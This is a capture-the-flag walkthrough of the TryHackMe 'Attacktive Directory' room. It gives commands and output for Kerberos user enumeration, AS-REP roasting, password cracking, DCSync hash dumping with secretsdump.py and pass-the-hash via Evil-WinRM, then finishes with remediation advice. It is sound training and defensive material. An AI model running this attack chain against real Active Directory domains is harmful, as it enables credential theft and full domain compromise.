<div align="center">
  <a href="../README.md">⬅️ <b>Back to TryHackMe Tracker</b></a> | <a href="../../README.md">🏠 <b>Portfolio Root</b></a>
</div>

<br>

<div align="center">
  <h1>🏰 Attacktive Directory — Machine Walkthrough 🏰</h1>
  <p><b>Platform:</b> TryHackMe | <b>Room:</b> <a href="https://tryhackme.com/room/attacktivedirectory">Attacktive Directory</a> | <b>Difficulty:</b> Medium | <b>Target OS:</b> Windows Server 2019 Active Directory</p>
  <p><b>Domain:</b> <code>spookysec.local</code> | <b>NetBIOS:</b> <code>THM-AD</code> | <b>DC Hostname:</b> <code>AttacktiveDirectory.spookysec.local</code></p>
  <p><i>Date Completed: 25 November 2026</i></p>

[![Platform - TryHackMe](https://img.shields.io/badge/Platform-TryHackMe-red?style=flat-square&logo=tryhackme)](https://tryhackme.com/)
[![Room - Attacktive Directory](https://img.shields.io/badge/Room-Attacktive%20Directory-blueviolet?style=flat-square&logo=windows)](https://tryhackme.com/room/attacktivedirectory)
[![Difficulty - Medium](https://img.shields.io/badge/Difficulty-Medium-orange?style=flat-square)](./README.md)
[![Status - Solved](https://img.shields.io/badge/Status-100%25%20Completed%20(3%20Flags)-success?style=flat-square&logo=checkmarx)](./README.md)
[![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-T1595%20%7C%20T1087%20%7C%20T1558.004%20%7C%20T1003.006%20%7C%20T1550.002-red?style=flat-square)](https://attack.mitre.org/)
[![CVSS v3.1](https://img.shields.io/badge/Max%20Severity-9.8%20(Critical)-critical?style=flat-square)](https://nvd.nist.gov/vuln-metrics/cvss/v3-calculator)
</div>

---

## 🎯 Target & Mission Objective
> **Conduct an end-to-end penetration test and security audit against an insecure Windows Active Directory Domain Controller (`spookysec.local`). The assessment requires enumerating exposed network and directory services via Nmap, performing Kerberos pre-authentication username discovery using Kerbrute, executing an AS-REP Roasting attack against service account `svc-admin` using Impacket's `GetNPUsers.py`, cracking the Kerberos 5 AS-REP hash with John the Ripper to obtain plaintext credentials (`management2005`), performing authenticated SMB share enumeration to recover a base64-encoded backup administrator credential (`backup:backup2517860`), abusing Active Directory replication privileges via DRSUAPI with Impacket's `secretsdump.py` to dump `NTDS.DIT` password hashes, and executing a Pass-the-Hash attack using Evil-WinRM to achieve full Domain Admin command execution and exfiltrate all user and root flags.**

- **Target System:** Windows Server 2019 (Build `10.0.17763`), Domain: `spookysec.local`, Domain Controller: `AttacktiveDirectory.spookysec.local` (`THM-AD`).
- **Attacker Workstation:** Kali Linux (`AMAR.P` on TryHackMe).
- **Primary Tooling:** `Nmap`, `Kerbrute`, `Impacket` (`GetNPUsers.py`, `secretsdump.py`), `John the Ripper`, `smbclient`, `Evil-WinRM`, `base64`.

<div align="center">
  <img src="./images/Screenshot_2026-11-23_01-44-31.png" alt="TryHackMe Attacktive Directory Room Dashboard" width="850px">
  <br><i>Figure 1: TryHackMe Attacktive Directory Room Overview & Activity Tracking.</i>
</div>

<br>

---

## 🛠️ Tools & Technologies Used
| Tool | Purpose in Assessment |
| :--- | :--- |
| **Nmap** | Comprehensive port scanning, Active Directory service fingerprinting, and NetBIOS name resolution. |
| **Kerbrute** | Rapid Kerberos pre-authentication username enumeration (`userenum`) against the Domain Controller KDC. |
| **Impacket `GetNPUsers.py`** | Harvesting Kerberos 5 AS-REP ticket hashes for accounts with Kerberos pre-authentication disabled (`DONT_REQ_PREAUTH`). |
| **John the Ripper** | High-performance offline dictionary cracking of AS-REP hashes (`krb5asrep`) using `rockyou.txt`. |
| **smbclient** | Interactive SMB share listing (`-L`) and authenticated backup directory extraction. |
| **Impacket `secretsdump.py`** | Performing DCSync attacks via Microsoft DRSUAPI RPC calls to extract all domain password hashes from `NTDS.DIT`. |
| **Evil-WinRM** | PowerShell remote management client executing Pass-the-Hash (`-H`) authentication to obtain interactive administrative shells. |

<br>

---

## 🏁 Flag Capture Matrix (3 / 3 Flags Solved)

| Flag Target | Account Name | Target Artifact Path | Captured Flag Value |
| :---: | :--- | :--- | :--- |
| **User Flag** | `svc-admin` | `C:\Users\svc-admin\desktop\user.txt.txt` | `TryHackMe{K3rb3r0s_Pr3_4uth}` |
| **PrivEsc Flag** | `backup` | `C:\Users\backup\desktop\PrivEsc.txt` | `TryHackMe{B4ckM3UpSc0tty!}` |
| **Domain Admin Flag** | `Administrator` | `C:\Users\Administrator\desktop\root.txt` | `TryHackMe{4ctiveD1rectoryM4st3r}` |

<br>

---

## 🗺️ MITRE ATT&CK® Enterprise Mapping
| Tactic | Technique ID | Technique Name | Description in Challenge |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Full-port TCP port discovery identifying Kerberos, LDAP, SMB, and WinRM endpoints. |
| **Discovery** | `T1087.002` | Account Discovery: Domain Account | Brute-forcing valid Active Directory user accounts using Kerbrute. |
| **Credential Access** | `T1558.004` | Steal or Forge Kerberos Tickets: AS-REP Roasting | Requesting encrypted TGTs for accounts without Kerberos pre-authentication requirement. |
| **Credential Access** | `T1110.002` | Brute Force: Password Cracking | Offline dictionary cracking of AS-REP hashes using John the Ripper and `rockyou.txt`. |
| **Lateral Movement** | `T1021.002` | Remote Services: SMB/Windows Admin Shares | Authenticating to SMB over port 445/tcp to access the `backup` network share. |
| **Collection** | `T1005` | Data from Local System | Recovering base64-encoded credentials from `backup_credentials.txt`. |
| **Credential Access** | `T1003.006` | OS Credential Dumping: DCSync | Leveraging Domain Controller replication rights (DRSUAPI) to dump `NTDS.DIT`. |
| **Defense Evasion / Lateral Movement** | `T1550.002` | Use Alternate Authentication Material: Pass the Hash | Authenticating as Domain Administrator over WinRM using NTLM password hash (`-H`). |
| **Execution** | `T1059.001` | Command and Scripting Interpreter: PowerShell | Interactive remote PowerShell administration through Evil-WinRM. |

<br>

---

## 🔍 Phase 1: Port Scanning & Active Directory Reconnaissance

### 1. Full TCP Port Sweep
An initial comprehensive Nmap scan was executed targeting all 65,535 TCP ports:

```bash
nmap -sV -sC -p- -vv 10.48.168.36
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_03-21-13.png" alt="Nmap full TCP sweep discovering Active Directory services" width="850px">
  <br><i>Figure 2: Initial Nmap TCP port sweep revealing full Active Directory domain controller services.</i>
</div>

<br>

### 2. Service Versioning & Domain Fingerprinting
A targeted script and version probe revealed the detailed domain architecture:

```bash
nmap -Pn -sV -sC 10.48.168.36
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_03-33-53.png" alt="Nmap service scan showing domain spookysec.local and DC ATTACKTIVEDIREC" width="850px">
  <br><i>Figure 3: Nmap Service Detection — Identification of spookysec.local and NetBIOS domain THM-AD.</i>
</div>

<br>

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-23 08:27:12Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: spookysec.local)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: spookysec.local)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=AttacktiveDirectory.spookysec.local
| rdp-ntlm-info: 
|   Target_Name: THM-AD
|   NetBIOS_Domain_Name: THM-AD
|   NetBIOS_Computer_Name: ATTACKTIVEDIREC
|   DNS_Domain_Name: spookysec.local
|   DNS_Computer_Name: AttacktiveDirectory.spookysec.local
|   Product_Version: 10.0.17763
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
```

#### 🔎 Key Reconnaissance Takeaways
- **Active Directory Domain:** `spookysec.local` (Invalid TLD: `.local`)
- **NetBIOS Domain Name:** `THM-AD`
- **NetBIOS Computer Name:** `ATTACKTIVEDIREC`
- **Domain Controller FQDN:** `AttacktiveDirectory.spookysec.local`
- **Operating System:** Windows Server 2019 (Build `10.0.17763`)
- **Authentication Services:** Kerberos (88/tcp), LDAP/GC (389/3268/tcp), SMB (445/tcp), WinRM (5985/tcp).

<br>

---

## 👥 Phase 2: Kerberos Username Enumeration (Kerbrute)

### 1. Tooling & Wordlist Setup
Because Kerberos port 88 is exposed, we can perform fast username pre-authentication enumeration using **Kerbrute**. Unlike SMB, Kerberos user enumeration does not trigger Windows account lockout policies when checking for valid user principals.

```bash
# Download and install Kerbrute
wget https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_linux_amd64
chmod +x kerbrute_linux_amd64
sudo mv kerbrute_linux_amd64 /usr/local/bin/kerbrute

# Download room userlist
curl https://raw.githubusercontent.com/Sq00ky/attacktive-directory-tools/master/userlist.txt > userc.txt
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_03-36-44.png" alt="Downloading Kerbrute and userlist" width="850px">
  <br><i>Figure 4: Kerbrute Setup and userlist download.</i>
</div>

<br>

### 2. Executing Kerbrute `userenum`
Running `kerbrute userenum` against the Domain Controller:

```bash
kerbrute userenum -d spookysec.local --dc 10.48.168.36 userc.txt
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_03-52-25.png" alt="Kerbrute user enumeration discovering valid domain accounts" width="850px">
  <br><i>Figure 5: Kerbrute Enumeration — Discovery of 8 unique domain usernames.</i>
</div>

<br>

The scan successfully isolated 8 unique valid domain user accounts:
- `james`
- `svc-admin` (Notable service account)
- `robin`
- `darkstar`
- `administrator`
- `backup` (Notable backup account)
- `paradox`
- `ori`

These usernames were saved to `validusers.txt` for subsequent credential attacks:

<div align="center">
  <img src="./images/Screenshot_2026-11-23_03-48-51.png" alt="validusers.txt text file containing discovered accounts" width="800px">
  <br><i>Figure 6: Valid Domain Accounts Compiled into validusers.txt.</i>
</div>

<br>

---

## 🎯 Phase 3: AS-REP Roasting & Password Cracking (Flag 1)

### 1. Harvesting Kerberos AS-REP Hashes
With a list of valid domain usernames, we query the Kerberos Key Distribution Center (KDC) using Impacket's `GetNPUsers.py` to identify accounts configured with the `UF_DONT_REQUIRE_PREAUTH` attribute (User does not require Kerberos pre-authentication):

```bash
/usr/share/doc/python3-impacket/examples/GetNPUsers.py spookysec.local/ -dc-ip 10.48.168.36 -usersfile validusers.txt -request
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_03-59-38.png" alt="Impacket GetNPUsers.py extracting AS-REP hash for svc-admin" width="850px">
  <br><i>Figure 7: AS-REP Roasting — Successfully extracting TGT hash for svc-admin.</i>
</div>

<br>

The service account `svc-admin` does not require pre-authentication, immediately disclosing its Kerberos AS-REP ticket hash:

```text
$krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:e6ae402d7384a99bb9d278b9fbcaf846$c4127127d02599443ba4a54b689d4093f33e253c110e740eb299ebae198fb3ad4fe21fe5cd15c217e510f6f75d021aac53439d0410bbee3c91f2d7beeb6e24cf4027fecf8b9fcbfb32d557d18895ad40bbf4e300c141cd00469a2c56ed07c7eb68835488354b95434fca22806ed120702abac19eb445cb51b9ee01d57dae2f0aaaa35110ec7a1855209b1212daa58cafa67dfe86ea4cb8319341581baf8136b4b5f5338bf7cf46b5741749e7076a5934c2d9f51f1c021adcf25155349af5ddae9e470ede20627d93d4e21151ca05c7cfcbbd10cec44acb4827e124eec9275896ad6596bcdf1ffbc1a0801cbf0eef06d15aa4e
```

The hash was saved into `attacktive-hash.txt`:

<div align="center">
  <img src="./images/Screenshot_2026-11-23_04-07-19.png" alt="Raw AS-REP hash in attacktive-hash.txt" width="850px">
  <br><i>Figure 8: Raw Kerberos 5 AS-REP etype 23 Hash saved to disk.</i>
</div>

<br>

### 2. Offline Password Cracking with John the Ripper
The hash was submitted to John the Ripper using the `rockyou.txt` dictionary:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt attacktive-hash.txt
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_04-06-49.png" alt="John the Ripper cracking svc-admin password" width="850px">
  <br><i>Figure 9: John the Ripper Cracking AS-REP Hash — management2005 recovered in 3 seconds.</i>
</div>

<br>

```text
Loaded 1 password hash (krb5asrep, Kerberos 5 AS-REP etype 17/18/23)
management2005   ($krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL)
1g 0:00:00:03 DONE 0.3184g/s 1859Kp/s
```

- **Hashcat Format / Mode:** `Kerberos 5 AS-REP etype 23` (Hashcat mode `18200`)
- **Cracked Credentials:** `svc-admin:management2005`

*(Note: The user flag for `svc-admin` is retrieved in Phase 5 via WinRM: `TryHackMe{K3rb3r0s_Pr3_4uth}`)*

<br>

---

## 📂 Phase 4: Authenticated SMB Enumeration & Credential Harvesting

### 1. Mapping Domain SMB Shares
Using our compromised credentials `svc-admin:management2005`, we connect to the SMB service to list all shared folders:

```bash
smbclient -L //10.48.168.36 -U 'svc-admin' -m SMB3 -W SPOOKYSEC.LOCAL
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_04-16-25.png" alt="smbclient listing domain shares" width="850px">
  <br><i>Figure 10: Authenticated SMB Share Listing — Discovery of non-standard backup share.</i>
</div>

<br>

The server returned 6 shares:
- `ADMIN$` (Remote Admin)
- `backup` (Custom Backup share!)
- `C$` (Default drive share)
- `IPC$` (Remote IPC)
- `NETLOGON` (Logon server share)
- `SYSVOL` (Logon server share)

### 2. Accessing the `backup` Share
Connecting interactively to the `backup` share:

```bash
smbclient //10.48.168.36/backup -U 'svc-admin'
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_04-19-24.png" alt="smbclient inside backup share listing backup_credentials.txt" width="800px">
  <br><i>Figure 11: backup Share Contents — Discovery of backup_credentials.txt.</i>
</div>

<br>

```text
smb: \> ls
  .                                   D        0  Sat Apr  4 15:08:39 2020
  ..                                  D        0  Sat Apr  4 15:08:39 2020
  backup_credentials.txt              A       48  Sat Apr  4 15:08:53 2020
```

### 3. Exfiltrating & Decoding Backup Credentials
Downloading `backup_credentials.txt` to the attacker workstation and inspecting its contents:

```bash
cat backup_credentials.txt
echo "YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw" | base64 -d
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_04-24-18.png" alt="Base64 decoding backup_credentials.txt" width="850px">
  <br><i>Figure 12: Base64 Decoded Credentials for backup@spookysec.local.</i>
</div>

<br>

```text
YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw
--> backup@spookysec.local:backup2517860
```

- **Harvested Domain Credentials:** `backup:backup2517860`

*(Note: The privesc flag for `backup` is retrieved in Phase 5 via WinRM: `TryHackMe{B4ckM3UpSc0tty!}`)*

<br>

---

## ⚡ Phase 5: Domain Privilege Escalation via DCSync / DRSUAPI

### 1. Vulnerability Analysis: Active Directory Directory Replication Rights
The domain account `backup` is a member of the **Backup Operators** or delegated with directory synchronization privileges:
- `Replicating Directory Changes`
- `Replicating Directory Changes All`

<div align="center">
  <img src="./images/Screenshot_2026-11-25_09-59-38.png" alt="Active Directory replication permissions explanation" width="800px">
  <br><i>Figure 13: Active Directory Directory Synchronization Permissions for the backup account.</i>
</div>

<br>

These rights permit the account to masquerade as another Domain Controller and request directory synchronization updates via the **Directory Replication Service (DRS) Remote Protocol (DRSUAPI)**, effectively allowing full dumping of all password hashes in `NTDS.DIT` without running code on the Domain Controller.

### 2. Dumping `NTDS.DIT` with Impacket `secretsdump.py`
Executing `secretsdump.py` targeting the Domain Controller using `backup`'s credentials:

```bash
/usr/share/doc/python3-impacket/examples/secretsdump.py spookysec.local/backup:backup2517860@10.48.168.36
```

<div align="center">
  <img src="./images/Screenshot_2026-11-23_04-31-29.png" alt="secretsdump.py dumping NTDS.DIT via DRSUAPI" width="850px">
  <br><i>Figure 14: DRSUAPI NTDS.DIT Dump — Extracting all domain user password hashes.</i>
</div>

<br>

<div align="center">
  <img src="./images/Screenshot_2026-11-23_04-31-50.png" alt="secretsdump.py completed output with Kerberos keys" width="850px">
  <br><i>Figure 15: secretsdump.py Output — Recovering Administrator NTLM hash and Kerberos keys.</i>
</div>

<br>

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:0e2ed8158c27bed09861033026be4c21:::
spookysec.local\svc-admin:1114:aad3b435b51404eeaad3b435b51404ee:fc0f1e5359e372aa1f69147375ba6809:::
spookysec.local\backup:1118:aad3b435b51404eeaad3b435b51404ee:19741bde08e135f4b40f1ca9aab45538:::
```

- **Domain Administrator NTLM Hash:** `0e0363213e37b94221497260b0bcb4fc`

<br>

---

## 🚩 Phase 6: Pass-the-Hash & Flag Recovery

### 1. Authenticating as Domain Administrator via Evil-WinRM
Because port 5985/tcp (WinRM) is open, we can authenticate directly with the Administrator's NTLM hash using **Evil-WinRM** with the `-H` option (Pass-the-Hash):

*(Note: Machine was rebooted on 2026-11-25 to IP `10.48.133.124`)*

```bash
evil-winrm -i 10.48.133.124 -u 'Administrator' -H '0e0363213e37b94221497260b0bcb4fc'
```

<div align="center">
  <img src="./images/Screenshot_2026-11-25_07-13-45.png" alt="Evil-WinRM interactive shell as Administrator" width="850px">
  <br><i>Figure 16: Evil-WinRM Session — Authenticated as thm-ad\administrator.</i>
</div>

<br>

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
thm-ad\administrator
```

### 2. Capturing Domain Administrator Root Flag
Navigating to the Administrator's Desktop:

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> cd desktop
*Evil-WinRM* PS C:\Users\Administrator\desktop> ls
    Directory: C:\Users\Administrator\desktop
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         4/4/2020  11:39 AM             32 root.txt

*Evil-WinRM* PS C:\Users\Administrator\desktop> cat root.txt
TryHackMe{4ctiveD1rectoryM4st3r}
```

<div align="center">
  <img src="./images/Screenshot_2026-11-25_07-15-57.png" alt="Reading root.txt flag" width="600px">
  <br><i>Figure 17: Administrator Root Flag Captured.</i>
</div>

<br>

> 🎯 **Captured Administrator Flag:** `TryHackMe{4ctiveD1rectoryM4st3r}`

<br>

### 3. Capturing Backup Account PrivEsc Flag
Navigating to the `backup` user desktop:

```powershell
*Evil-WinRM* PS C:\Users\Administrator\desktop> cd C:\Users\backup\desktop
*Evil-WinRM* PS C:\Users\backup\desktop> ls
    Directory: C:\Users\backup\desktop
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         4/4/2020  12:19 PM             26 PrivEsc.txt

*Evil-WinRM* PS C:\Users\backup\desktop> cat PrivEsc.txt
TryHackMe{B4ckM3UpSc0tty!}
```

<div align="center">
  <img src="./images/Screenshot_2026-11-25_07-18-41.png" alt="Reading PrivEsc.txt flag in backup desktop" width="750px">
  <br><i>Figure 18: Backup User PrivEsc Flag Captured.</i>
</div>

<br>

> 🎯 **Captured Backup Flag:** `TryHackMe{B4ckM3UpSc0tty!}`

<br>

### 4. Capturing `svc-admin` User Flag
Navigating to the `svc-admin` user desktop:

```powershell
*Evil-WinRM* PS C:\Users\backup\desktop> cd C:\Users\svc-admin\desktop
*Evil-WinRM* PS C:\Users\svc-admin\desktop> ls
    Directory: C:\Users\svc-admin\desktop
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         4/4/2020  12:18 PM             28 user.txt.txt

*Evil-WinRM* PS C:\Users\svc-admin\desktop> cat user.txt.txt
TryHackMe{K3rb3r0s_Pr3_4uth}
```

<div align="center">
  <img src="./images/Screenshot_2026-11-25_07-22-02.png" alt="Reading user.txt.txt flag in svc-admin desktop" width="750px">
  <br><i>Figure 19: svc-admin User Flag Captured.</i>
</div>

<br>

> 🎯 **Captured User Flag:** `TryHackMe{K3rb3r0s_Pr3_4uth}`

<br>

---

## 📝 TryHackMe Room Question & Answer Summary

### Task 3: Welcome to Attacktive Directory & Enumeration
<div align="center">
  <img src="./images/Screenshot_2026-11-25_09-57-20.png" alt="Task 3 submitted questions and answers" width="850px">
  <br><i>Figure 20: Task 3 Submitted Answers.</i>
</div>

<br>

| Question | Answer |
| :--- | :--- |
| What tool will allow us to enumerate port 139/445? | `enum4linux` |
| What is the NetBIOS-Domain Name of the machine? | `THM-AD` |
| What invalid TLD do people commonly use for their Active Directory Domain? | `.local` |

<br>

### Task 4: Enumerating Users via Kerberos
<div align="center">
  <img src="./images/Screenshot_2026-11-25_09-58-03.png" alt="Task 4 submitted questions and answers" width="850px">
  <br><i>Figure 21: Task 4 Submitted Answers.</i>
</div>

<br>

| Question | Answer |
| :--- | :--- |
| What command within Kerbrute will allow us to enumerate valid usernames? | `userenum` |
| What notable account is discovered? (These should jump out at you) | `svc-admin` |
| What is the other notable account is discovered? (These should jump out at you) | `backup` |

<br>

### Task 5: Abusing Kerberos (ASREPRoasting)
<div align="center">
  <img src="./images/Screenshot_2026-11-25_09-58-38.png" alt="Task 5 submitted questions and answers" width="850px">
  <br><i>Figure 22: Task 5 Submitted Answers.</i>
</div>

<br>

| Question | Answer |
| :--- | :--- |
| Which user account can you query a ticket from with no password? | `svc-admin` |
| Looking at the Hashcat Examples Wiki page, what type of Kerberos hash did we retrieve from the KDC? | `Kerberos 5 AS-REP etype 23` |
| What mode is the hash? | `18200` |
| Now crack the hash with the modified password list provided, what is the user accounts password? | `management2005` |

<br>

### Task 6: Back to the Basics (SMB Enumeration)
<div align="center">
  <img src="./images/Screenshot_2026-11-25_09-59-07.png" alt="Task 6 submitted questions and answers" width="850px">
  <br><i>Figure 23: Task 6 Submitted Answers.</i>
</div>

<br>

| Question | Answer |
| :--- | :--- |
| What utility can we use to map remote SMB shares? | `smbclient` |
| Which option will list shares? | `-L` |
| How many remote shares is the server listing? | `6` |
| There is one particular share that we have access to that contains a text file. Which share is it? | `backup` |
| What is the content of the file? | `YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw` |
| Decoding the contents of the file, what is the full contents? | `backup@spookysec.local:backup2517860` |

<br>

### Task 7: Elevating Privileges within the Domain
<div align="center">
  <img src="./images/Screenshot_2026-11-25_10-00-07.png" alt="Task 7 submitted questions and answers" width="850px">
  <br><i>Figure 24: Task 7 Submitted Answers.</i>
</div>

<br>

| Question | Answer |
| :--- | :--- |
| What method allowed us to dump NTDS.DIT? | `DRSUAPI` |
| What is the Administrators NTLM hash? | `0e0363213e37b94221497260b0bcb4fc` |
| What method of attack could allow us to authenticate as the user without the password? | `Pass The Hash` |
| Using a tool called Evil-WinRM what option will allow us to use a hash? | `-H` |

<br>

### Task 8: Flag Submission Panel
<div align="center">
  <img src="./images/Screenshot_2026-11-25_10-00-29.png" alt="Task 8 Flag Submission Panel showing 100% completion" width="850px">
  <br><i>Figure 25: 100% Room Completion on TryHackMe.</i>
</div>

<br>

---

## 🛡️ Enterprise Defensive Hardening & Remediation Blueprint

### 1. Root Cause Analysis
| Finding | Severity | CVSS v3.1 Base Score | Business Impact |
| :--- | :---: | :---: | :--- |
| **Kerberos Pre-Authentication Disabled** | High | 7.5 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`) | Allowed unauthenticated attackers to request AS-REP hashes and crack service passwords offline. |
| **Plaintext Credential Storage in SMB Shares** | High | 7.5 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`) | Disclosed base64-encoded credentials for a privileged backup account. |
| **Over-Privileged Backup Account (DRSUAPI Rights)** | Critical | 9.8 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`) | Permitted full DCSync replication and total domain credential exposure. |
| **NTLM Authentication & Pass-the-Hash Enabled** | High | 8.8 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`) | Allowed direct administrative remote shell access via WinRM using raw password hashes. |

### 2. Actionable Hardening Recommendations
1. **Enforce Kerberos Pre-Authentication:**
   - Audit Active Directory for accounts with `Do not require Kerberos preauthentication` (`DONT_REQ_PREAUTH`) enabled:
     ```powershell
     Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True} -Properties DoesNotRequirePreAuth
     ```
   - Disable this flag across all service and user accounts.
2. **Restrict Directory Replication (DCSync) Permissions:**
   - Only Domain Controllers and trusted replication agents should have `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` rights.
   - Audit and strip these rights from non-DC accounts like `backup`.
3. **Eliminate Plaintext Credentials on File Shares:**
   - Scan SMB shares for exposed sensitive files (`*_credentials.txt`, `config.xml`).
   - Implement Group Managed Service Accounts (gMSA) for backup processes rather than static user accounts.
4. **Disable Legacy NTLM & Restrict WinRM:**
   - Enforce Kerberos-only authentication and enable `Network Security: Restrict NTLM: Outgoing traffic to remote servers`.
   - Restrict WinRM (port 5985/5986) to dedicated administrative jump hosts via Windows Defender Firewall.

---

<div align="center">
  <i>Part of the TryHackMe Penetration Testing & Active Directory Portfolio by Amar P.</i>
</div>
